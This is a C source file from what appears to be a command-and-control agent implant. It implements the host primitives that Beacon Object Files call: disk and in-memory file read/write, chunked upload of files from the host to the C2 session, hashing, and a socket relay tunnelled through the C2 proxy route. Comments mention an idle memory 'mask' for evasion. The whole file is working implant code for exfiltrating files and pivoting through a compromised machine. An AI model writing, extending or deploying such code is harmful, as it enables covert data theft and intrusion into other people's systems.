/*
 * bof_host.c — host primitives a BOF reaches through the loader.
 *
 * This file is platform-neutral: file reads, memfs, uploads and hashing are
 * the same everywhere; the socket relay is platform-local. A BOF never sees a
 * file descriptor, a socket or a key.
 */

#include "bof_host.h"

#include "platform.h"

#include <limits.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define C2_BOF_FILE_MAX (64u * 1024u * 1024u)

/* Bounds on a BOF-supplied idle deadline: a relay must end, or the agent can
 * never mask again. */
#define C2_RELAY_IDLE_MIN_S 1
#define C2_RELAY_IDLE_MAX_S (24 * 60 * 60)
#define C2_PROXY_READ_TIMEOUT_S 2

/* Synchronous host operations in flight. They all run on the agent main
 * thread, so they already cannot overlap the idle mask; the counter turns
 * that invariant into something the sleep path can check. */
static atomic_int g_bof_ops;

static void bof_op_enter(void) {
  atomic_fetch_add_explicit(&g_bof_ops, 1, memory_order_relaxed);
}

static void bof_op_leave(void) {
  atomic_fetch_sub_explicit(&g_bof_ops, 1, memory_order_relaxed);
}

static void set_status_err(char *err, int cap, c2_status st) {
  c2_err_set(err, cap, c2_status_str(st));
}

static void set_too_large_err(char *err, int err_cap) {
  if (err == NULL || err_cap <= 0)
    return;
  snprintf(err, (size_t)err_cap, "file too large (limit %lu bytes)",
           (unsigned long)C2_BOF_FILE_MAX);
}

static c2_status read_disk(const char *path, uint8_t **out, size_t *out_len) {
  *out = NULL;
  *out_len = 0;
  if (path == NULL)
    return C2_ERR_ARG;
  c2_fs_stat sb;
  if (c2_fs_stat_path(path, &sb) != C2_OK || !sb.is_regular)
    return C2_ERR_IO;
  if (sb.size > C2_BOF_FILE_MAX)
    return C2_ERR_OVERFLOW;
  size_t len = (size_t)sb.size;
  uint8_t *buf = (uint8_t *)malloc(len > 0 ? len : 1);
  if (buf == NULL)
    return C2_ERR_NOMEM;
  FILE *f = fopen(path, "rb");
  if (f == NULL) {
    free(buf);
    return C2_ERR_IO;
  }
  if (len > 0 && fread(buf, 1, len, f) != len) {
    free(buf);
    fclose(f);
    return C2_ERR_IO;
  }
  fclose(f);
  *out = buf;
  *out_len = len;
  return C2_OK;
}

static c2_status read_mem(c2_memfile *mem, const char *path, uint8_t **out,
                          size_t *out_len) {
  *out = NULL;
  *out_len = 0;
  if (mem == NULL)
    return C2_ERR_ARG;
  char key[C2_PATH_MAX];
  size_t key_len = c2_memfile_path_key(path, key, sizeof(key));
  if (key_len == 0)
    return C2_ERR_ARG;
  return c2_memfile_read_alloc(mem, c2_str_of(key, key_len), out, out_len);
}

static int bof_read_impl(void *vctx, const char *path, uint8_t **out,
                         size_t *len, char *err, int err_cap) {
  c2_bof_host_ctx *ctx = (c2_bof_host_ctx *)vctx;
  if (ctx == NULL || path == NULL || path[0] == '\0' || out == NULL ||
      len == NULL) {
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  *out = NULL;
  *len = 0;

  c2_status st;
  if (c2_memfile_is_path(path)) {
    st = read_mem(ctx->mem, path, out, len);
  } else {
    st = read_disk(path, out, len);
  }
  if (st == C2_ERR_OVERFLOW)
    set_too_large_err(err, err_cap);
  else if (st != C2_OK)
    set_status_err(err, err_cap, st);
  return (int)st;
}

static int bof_write_impl(void *vctx, const char *path, const uint8_t *data,
                          size_t len, char *err, int err_cap) {
  c2_bof_host_ctx *ctx = (c2_bof_host_ctx *)vctx;
  if (ctx == NULL || path == NULL || path[0] == '\0' ||
      (len > 0 && data == NULL)) {
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }

  if (c2_memfile_is_path(path)) {
    char key[C2_PATH_MAX];
    size_t key_len = c2_memfile_path_key(path, key, sizeof(key));
    if (key_len == 0) {
      c2_err_set(err, err_cap, "invalid path");
      return C2_ERR_ARG;
    }
    c2_status st =
        c2_memfile_write(ctx->mem, c2_str_of(key, key_len), data, len);
    if (st != C2_OK)
      set_status_err(err, err_cap, st);
    return (int)st;
  }

  FILE *f = fopen(path, "wb");
  if (f == NULL) {
    c2_err_set(err, err_cap, "cannot open destination");
    return C2_ERR_IO;
  }
  size_t wrote = len > 0 ? fwrite(data, 1, len, f) : 0;
  int failed = ferror(f) || wrote != len;
  if (fclose(f) != 0)
    failed = 1;
  if (failed) {
    c2_err_set(err, err_cap, "cannot write destination");
    return C2_ERR_IO;
  }
  return C2_OK;
}

/* The session pulls upload chunks; a disk source reads on demand, a memfs
 * source is already in memory. */
static c2_status disk_chunk(void *vctx, uint8_t *out, size_t cap, size_t *len) {
  FILE *f = (FILE *)vctx;
  size_t n = fread(out, 1, cap, f);
  if (n == 0 && ferror(f))
    return C2_ERR_IO;
  *len = n;
  return C2_OK;
}

typedef struct {
  const uint8_t *data;
  size_t len;
  size_t off;
} mem_reader;

static c2_status mem_chunk(void *vctx, uint8_t *out, size_t cap, size_t *len) {
  mem_reader *r = (mem_reader *)vctx;
  if (r == NULL || len == NULL || (cap > 0 && out == NULL))
    return C2_ERR_ARG;
  if (r->off >= r->len) {
    *len = 0;
    return C2_OK;
  }
  size_t n = r->len - r->off;
  if (n > cap)
    n = cap;
  if (n > 0)
    memcpy(out, r->data + r->off, n);
  r->off += n;
  *len = n;
  return C2_OK;
}

static int bof_upload_impl(void *vctx, const char *token, const char *path,
                           unsigned long offset, char *err, int err_cap) {
  c2_bof_host_ctx *ctx = (c2_bof_host_ctx *)vctx;
  if (ctx == NULL || ctx->s == NULL || token == NULL || token[0] == '\0' ||
      path == NULL || path[0] == '\0') {
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  c2_str tok = c2_str_of(token, strlen(token));
  c2_status st;

  if (c2_memfile_is_path(path)) {
    char key[C2_PATH_MAX];
    size_t key_len = c2_memfile_path_key(path, key, sizeof(key));
    if (key_len == 0) {
      c2_err_set(err, err_cap, "invalid path");
      return C2_ERR_ARG;
    }
    uint8_t *data = NULL;
    size_t len = 0;
    st = c2_memfile_read_alloc(ctx->mem, c2_str_of(key, key_len), &data, &len);
    if (st != C2_OK) {
      set_status_err(err, err_cap, st);
      return (int)st;
    }
    if ((size_t)offset > len) {
      free(data);
      c2_err_set(err, err_cap, "offset past end of file");
      return C2_ERR_ARG;
    }
    mem_reader r = {data + (size_t)offset, len - (size_t)offset, 0};
    st = c2_session_upload_stream(ctx->s, tok, mem_chunk, &r);
    free(data);
    if (st != C2_OK) {
      set_status_err(err, err_cap, st);
      return (int)st;
    }
    return C2_OK;
  }

  c2_fs_stat sb;
  if (c2_fs_stat_path(path, &sb) != C2_OK) {
    c2_err_set(err, err_cap, "cannot stat source file");
    return C2_ERR_IO;
  }
  if (!sb.is_regular) {
    c2_err_set(err, err_cap, "source is not a regular file");
    return C2_ERR_ARG;
  }
  if ((uint64_t)offset > sb.size || offset > (unsigned long)LONG_MAX) {
    c2_err_set(err, err_cap, "offset past end of file");
    return C2_ERR_ARG;
  }
  FILE *f = fopen(path, "rb");
  if (f == NULL) {
    c2_err_set(err, err_cap, "cannot open source file");
    return C2_ERR_IO;
  }
  if (offset > 0 && fseek(f, (long)offset, SEEK_SET) != 0) {
    fclose(f);
    c2_err_set(err, err_cap, "cannot seek source file");
    return C2_ERR_IO;
  }
  st = c2_session_upload_stream(ctx->s, tok, disk_chunk, f);
  fclose(f);
  if (st != C2_OK) {
    set_status_err(err, err_cap, st);
    return (int)st;
  }
  return C2_OK;
}

static int bof_sha256_impl(void *vctx, const uint8_t *data, size_t len,
                           char *hex, size_t hex_cap, char *err, int err_cap) {
  c2_bof_host_ctx *ctx = (c2_bof_host_ctx *)vctx;
  if (ctx == NULL || ctx->s == NULL || (len > 0 && data == NULL) ||
      hex == NULL || hex_cap < C2_SHA256_BYTES * 2 + 1) {
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  const c2_crypto_backend *be = ctx->s->be;
  void *be_ctx = be != NULL ? be->ctx : NULL;
  if (be == NULL || be->sha256 == NULL) {
    c2_err_set(err, err_cap, "sha256 unavailable");
    return C2_ERR_UNSUPPORTED;
  }
  uint8_t digest[C2_SHA256_BYTES];
  if (be->sha256(be_ctx, data, len, digest) != 0) {
    c2_err_set(err, err_cap, "sha256 failed");
    return C2_ERR_CRYPTO;
  }
  c2_hex_encode(digest, sizeof(digest), hex);
  hex[sizeof(digest) * 2] = '\0';
  return C2_OK;
}

/* ------------------------------------------------------------------------- */
/* Public host operations                                                    */
/* ------------------------------------------------------------------------- */

int c2_bof_host_read(void *vctx, const char *path, uint8_t **out, size_t *len,
                     char *err, int err_cap) {
  bof_op_enter();
  int rc = bof_read_impl(vctx, path, out, len, err, err_cap);
  bof_op_leave();
  return rc;
}

int c2_bof_host_write(void *vctx, const char *path, const uint8_t *data,
                      size_t len, char *err, int err_cap) {
  bof_op_enter();
  int rc = bof_write_impl(vctx, path, data, len, err, err_cap);
  bof_op_leave();
  return rc;
}

int c2_bof_host_upload(void *vctx, const char *token, const char *path,
                       unsigned long offset, char *err, int err_cap) {
  bof_op_enter();
  int rc = bof_upload_impl(vctx, token, path, offset, err, err_cap);
  bof_op_leave();
  return rc;
}

typedef struct {
  c2_bof_list_cb cb;
  void *cbctx;
} bof_list_adapter;

static int bof_list_visit(void *vctx, const char *key, size_t plain_len) {
  bof_list_adapter *a = (bof_list_adapter *)vctx;
  if (a == NULL || a->cb == NULL || key == NULL)
    return 1;
  return a->cb(a->cbctx, key, (uint64_t)plain_len, 0);
}

static int bof_list_impl(void *vctx, const char *path, c2_bof_list_cb cb,
                         void *cbctx, char *err, int err_cap) {
  c2_bof_host_ctx *ctx = (c2_bof_host_ctx *)vctx;
  if (ctx == NULL || ctx->mem == NULL || path == NULL || path[0] == '\0' ||
      cb == NULL) {
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  if (!c2_memfile_is_path(path)) {
    c2_err_set(err, err_cap, "not a memfs path");
    return C2_ERR_ARG;
  }
  bof_list_adapter a = {cb, cbctx};
  c2_status st = c2_memfile_list(ctx->mem, path, bof_list_visit, &a);
  if (st != C2_OK)
    set_status_err(err, err_cap, st);
  return (int)st;
}

int c2_bof_host_list(void *vctx, const char *path, c2_bof_list_cb cb,
                     void *cbctx, char *err, int err_cap) {
  bof_op_enter();
  int rc = bof_list_impl(vctx, path, cb, cbctx, err, err_cap);
  bof_op_leave();
  return rc;
}

void c2_bof_host_release(void *vctx, void *ptr) {
  (void)vctx;
  if (ptr == NULL)
    return;
  bof_op_enter();
  free(ptr);
  bof_op_leave();
}

int c2_bof_host_sha256(void *vctx, const uint8_t *data, size_t len, char *hex,
                       size_t hex_cap, char *err, int err_cap) {
  bof_op_enter();
  int rc = bof_sha256_impl(vctx, data, len, hex, hex_cap, err, err_cap);
  bof_op_leave();
  return rc;
}

int c2_bof_host_relay(void *vctx, const char *token, int fd, int idle_seconds,
                      char *err, int err_cap) {
  c2_bof_host_ctx *ctx = (c2_bof_host_ctx *)vctx;
  if (ctx == NULL || ctx->s == NULL || ctx->s->config == NULL ||
      token == NULL || token[0] == '\0' || fd < 0) {
    if (fd >= 0)
      c2_platform_close_socket(fd);
    c2_err_set(err, err_cap, "invalid argument");
    return C2_ERR_ARG;
  }
  if (idle_seconds < C2_RELAY_IDLE_MIN_S)
    idle_seconds = C2_RELAY_IDLE_MIN_S;
  if (idle_seconds > C2_RELAY_IDLE_MAX_S)
    idle_seconds = C2_RELAY_IDLE_MAX_S;

  bof_op_enter();
  c2_secureconn sc;
  c2_status st = c2_session_open_route(ctx->s, ctx->s->config->routes.proxy,
                                       c2_str_of(token, strlen(token)), &sc);
  if (st != C2_OK) {
    bof_op_leave();
    c2_platform_close_socket(fd);
    set_status_err(err, err_cap, st);
    return (int)st;
  }
  st = c2_secureconn_set_timeout(&sc, C2_PROXY_READ_TIMEOUT_S);
  if (st != C2_OK) {
    c2_secureconn_close(&sc);
    bof_op_leave();
    c2_platform_close_socket(fd);
    set_status_err(err, err_cap, st);
    return (int)st;
  }

  int rc = c2_platform_relay_start(&sc, fd, idle_seconds, err, err_cap);
  if (rc != C2_OK) {
    c2_secureconn_close(&sc);
    c2_platform_close_socket(fd);
  }
  bof_op_leave();
  return rc;
}

int c2_bof_work_quiesce(void) {
  c2_platform_relay_reap();
  return (c2_platform_relay_live() ||
          atomic_load_explicit(&g_bof_ops, memory_order_relaxed) != 0)
             ? 1
             : 0;
}
